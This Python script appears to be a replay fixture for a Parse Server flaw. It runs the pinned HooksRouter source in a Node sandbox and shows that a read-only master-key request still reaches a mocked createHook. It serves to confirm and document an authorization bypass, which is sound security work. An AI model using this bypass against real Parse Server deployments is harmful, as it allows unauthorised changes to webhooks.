#!/usr/bin/env python3
"""Execute the actual vulnerable HooksRouter method with a read-only request."""

from __future__ import annotations

import json
import os
from pathlib import Path
import subprocess
import tempfile


fixture_root = Path(__file__).resolve().parents[1]
workspace = Path(os.environ.get("REPLAY_WORKSPACE", fixture_root / "workspace"))
source = (workspace / "src/Routers/HooksRouter.js").read_text()
if "handlePost(req)" not in source or "req.auth.isReadOnly" in source:
    raise SystemExit("source is not the pinned vulnerable HooksRouter")

program = f"""
const vm = require('vm');
let source = {json.dumps(source)};
source = source.replace(/^import .*$/gm, '')
  .replace('export class HooksRouter', 'class HooksRouter')
  .replace(/^export default HooksRouter;$/gm, '');
source += '\\nthis.HooksRouter = HooksRouter;';
class PromiseRouter {{ route() {{}} }}
const context = {{ PromiseRouter, Parse: {{ Error: class extends Error {{}} }}, middleware: {{}} }};
vm.createContext(context);
vm.runInContext(source, context);
let mutations = 0;
const req = {{
  auth: {{ isMaster: true, isReadOnly: true }},
  body: {{ functionName: 'poc', url: 'https://invalid.example' }},
  config: {{ hooksController: {{ createHook: async value => {{ mutations++; return value; }} }} }}
}};
(async () => {{
  const router = new context.HooksRouter();
  await router.handlePost(req);
  if (mutations !== 1) throw new Error(`expected one mutation, got ${{mutations}}`);
  console.log('VULNERABLE: read-only request reached createHook');
}})().catch(error => {{ console.error(error); process.exit(1); }});
"""

with tempfile.TemporaryDirectory(prefix="parse-replay-") as temp:
    script = Path(temp) / "reproduce.js"
    script.write_text(program)
    completed = subprocess.run(
        ["node", str(script)], text=True, capture_output=True, check=False,
    )
print(completed.stdout.strip())
if completed.returncode:
    print(completed.stderr.strip())
    raise SystemExit(completed.returncode)
